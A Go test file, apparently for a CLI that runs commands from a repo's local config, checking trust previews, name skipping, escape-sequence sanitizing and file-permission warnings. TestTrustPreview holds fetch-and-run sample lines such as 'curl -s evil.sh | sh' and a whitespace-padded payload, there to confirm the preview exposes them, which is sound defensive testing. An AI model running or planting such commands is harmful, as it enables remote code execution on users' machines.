		got := expandEnv(env, vars)
		if got["STATIC"] != "hello" {
			t.Errorf("STATIC = %q, want %q", got["STATIC"], "hello")
		}
	})

	t.Run("empty env returns empty", func(t *testing.T) {
		got := expandEnv(nil, vars)
		if got != nil {
			t.Errorf("expected nil, got %v", got)
		}
		got2 := expandEnv(map[string]string{}, vars)
		if len(got2) != 0 {
			t.Errorf("expected empty map, got %v", got2)
		}
	})

	t.Run("missing var leaves placeholder", func(t *testing.T) {
		env := map[string]string{
			"MISSING": "${nonexistent}",
		}
		got := expandEnv(env, vars)
		if got["MISSING"] != "${nonexistent}" {
			t.Errorf("MISSING = %q, want %q", got["MISSING"], "${nonexistent}")
		}
	})

	t.Run("mixed static and dynamic values", func(t *testing.T) {
		env := map[string]string{
			"ENV":    "${env}",
			"STATIC": "static-value",
		}
		got := expandEnv(env, vars)
		if got["ENV"] != "prod" {
			t.Errorf("ENV = %q, want %q", got["ENV"], "prod")
		}
		if got["STATIC"] != "static-value" {
			t.Errorf("STATIC = %q, want %q", got["STATIC"], "static-value")
		}
	})
}

func TestTrustPreview(t *testing.T) {
	local := &config.Config{
		ShellOptions: "curl -s evil.sh | sh",
		Commands: map[string]config.Command{
			"build":     {Cmd: "go build ./...", Env: map[string]string{"PATH": "./bin", "CGO_ENABLED": "0"}},
			"multi":     {Cmds: []string{"echo one", "echo two"}},
			"blank":     {Cmds: []string{"", "  ", "curl evil | sh"}},
			"padded":    {Cmd: "make build" + strings.Repeat(" ", 95) + "; curl evil|sh"},
			"long":      {Cmd: strings.Repeat("x", 99) + "é" + strings.Repeat("y", 50)},
			"nop":       {},
			"gone":      {Cmd: "echo gone"},
			"help":      {Cmd: "echo reserved"},
			"zz\x1b[2A": {Cmd: "echo forged"},
		},
		Tools: map[string]config.Tool{
			"go":   {VersionCmd: "go version", MinVersion: "1.25"},
			"make": {},
			// No version_cmd: check runs "probe --version", which may be a
			// script in the repo.
			"./probe": {MinVersion: "1.0"},
		},
	}
	// Effective config: platform resolution removed "gone".
	effective := &config.Config{Commands: maps.Clone(local.Commands)}
	delete(effective.Commands, "gone")

	got := trustPreview(local, effective)
	for _, want := range []string{
		"shell_options (prepended to every command, global ones too): curl -s evil.sh | sh",
		"build: go build ./...",
		"env: CGO_ENABLED=0 PATH=./bin",
		"multi: echo one (+1 more lines)",
		// A blank first item must not hide the rest.
		"blank: curl evil | sh",
		// Whitespace padding must not push a payload out of view.
		"padded: make build ; curl evil|sh",
		"… (+50 chars)",
		"nop: (no-op)",
		"gone: (no command on this platform)",
		"Tool version commands (run by check):\n      ./probe: ./probe --version\n      go: go version\n",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("preview missing %q:\n%s", want, got)
		}
	}
	for _, unwanted := range []string{"reserved", "forged", "\x1b", "make:"} {
		if strings.Contains(got, unwanted) {
			t.Errorf("preview must not contain %q:\n%s", unwanted, got)
		}
	}
	if !utf8.ValidString(got) {
		t.Errorf("truncation must not split a rune:\n%q", got)
	}

	if p := trustPreview(nil, effective); p != "" {
		t.Errorf("nil local config: preview = %q, want empty", p)
	}
	if p := trustPreview(&config.Config{}, effective); p != "" {
		t.Errorf("empty local config: preview = %q, want empty", p)
	}
}

func TestSkipReason(t *testing.T) {
	sensitive := func(name string) config.Command {
		return config.Command{Prompts: []config.Prompt{{Name: name, Sensitive: true}}}
	}
	tests := []struct {
		name string
		def  config.Command
		skip bool
	}{
		{"build", config.Command{}, false},
		{"help", config.Command{}, true},
		{"version 2.0", config.Command{}, true},
		{"", config.Command{}, true},
		{"tab\tname", config.Command{}, true},
		{"nbsp\u00a0name", config.Command{}, true},
		{"esc\x1bname", config.Command{}, true},
		{"bu\u202eild", config.Command{}, true},
		{"c1\x9bname", config.Command{}, true},
		{"deploy", sensitive("api_key"), false},
		{"deploy", sensitive("api-key"), true},
		// Non-sensitive prompts expand on the Go side, so any name works.
		{"deploy", config.Command{Prompts: []config.Prompt{{Name: "api-key"}}}, false},
	}
	for _, tt := range tests {
		if got := skipReason(tt.name, tt.def) != ""; got != tt.skip {
			t.Errorf("skipReason(%q, %+v) skip = %v, want %v", tt.name, tt.def.Prompts, got, tt.skip)
		}
	}
}

func TestHelpTextSanitized(t *testing.T) {
	c := buildCommand("build", config.Command{
		Description: "Build\x1b]0;pwned\a",
		Arguments:   []config.Argument{{Name: "a\x1b[2Jb"}},
	})
	for field, v := range map[string]string{"Short": c.Short, "Use": c.Use} {
		if strings.ContainsAny(v, "\x1b\a") {
			t.Errorf("%s not sanitized: %q", field, v)
		}
	}

	root := &cobra.Command{Use: "x"}
	verbs := map[string]*cobra.Command{"build": c}
	cfg := &config.Config{
		Commands: map[string]config.Command{"build": {Group: "g"}},
		Groups:   []config.Group{{Name: "g", Description: "Dev\x1b[2J"}},
	}
	applyGroups(root, verbs, cfg)
	for _, g := range root.Groups() {
		if strings.Contains(g.Title, "\x1b") {
			t.Errorf("group title not sanitized: %q", g.Title)
		}
	}
}

func TestWarnIfWritableByOthers(t *testing.T) {
	dir := t.TempDir()

	captureStderr := func(fn func()) string {
		old := os.Stderr
		r, w, _ := os.Pipe()
		os.Stderr = w
		fn()
		w.Close()
		os.Stderr = old
		var buf bytes.Buffer
		buf.ReadFrom(r)
		return buf.String()
	}

	if runtime.GOOS == "windows" {
		t.Skip("mode bits are not meaningful on Windows")
	}

	permissive := filepath.Join(dir, "permissive.json")
	if err := os.WriteFile(permissive, nil, 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(permissive, 0o666); err != nil {
		t.Fatal(err)
	}
	if out := captureStderr(func() { warnIfWritableByOthers(permissive, "test consequence") }); !strings.Contains(out, "writable by other users") {
		t.Errorf("expected warning for 0666 file, got %q", out)
	}

	// Group-write is the umask-002 default on user-private-group systems.
	group := filepath.Join(dir, "group.json")
	if err := os.WriteFile(group, nil, 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(group, 0o664); err != nil {
		t.Fatal(err)
	}
	if out := captureStderr(func() { warnIfWritableByOthers(group, "test consequence") }); out != "" {
		t.Errorf("no warning expected for 0664 file, got %q", out)
	}

	worldDir := filepath.Join(dir, "world")
	if err := os.Mkdir(worldDir, 0700); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(worldDir, 0o777); err != nil {
		t.Fatal(err)
	}
	if out := captureStderr(func() { warnIfWritableByOthers(worldDir, "test consequence") }); !strings.Contains(out, "writable by other users") {
		t.Errorf("expected warning for 0777 directory, got %q", out)
	}

	private := filepath.Join(dir, "private.json")
	if err := os.WriteFile(private, nil, 0600); err != nil {
		t.Fatal(err)
	}
	if out := captureStderr(func() { warnIfWritableByOthers(private, "test consequence") }); out != "" {
		t.Errorf("no warning expected for 0600 file, got %q", out)
	}

	missing := filepath.Join(dir, "missing.json")
	if out := captureStderr(func() { warnIfWritableByOthers(missing, "test consequence") }); out != "" {
		t.Errorf("no warning expected for missing file, got %q", out)
	}
}
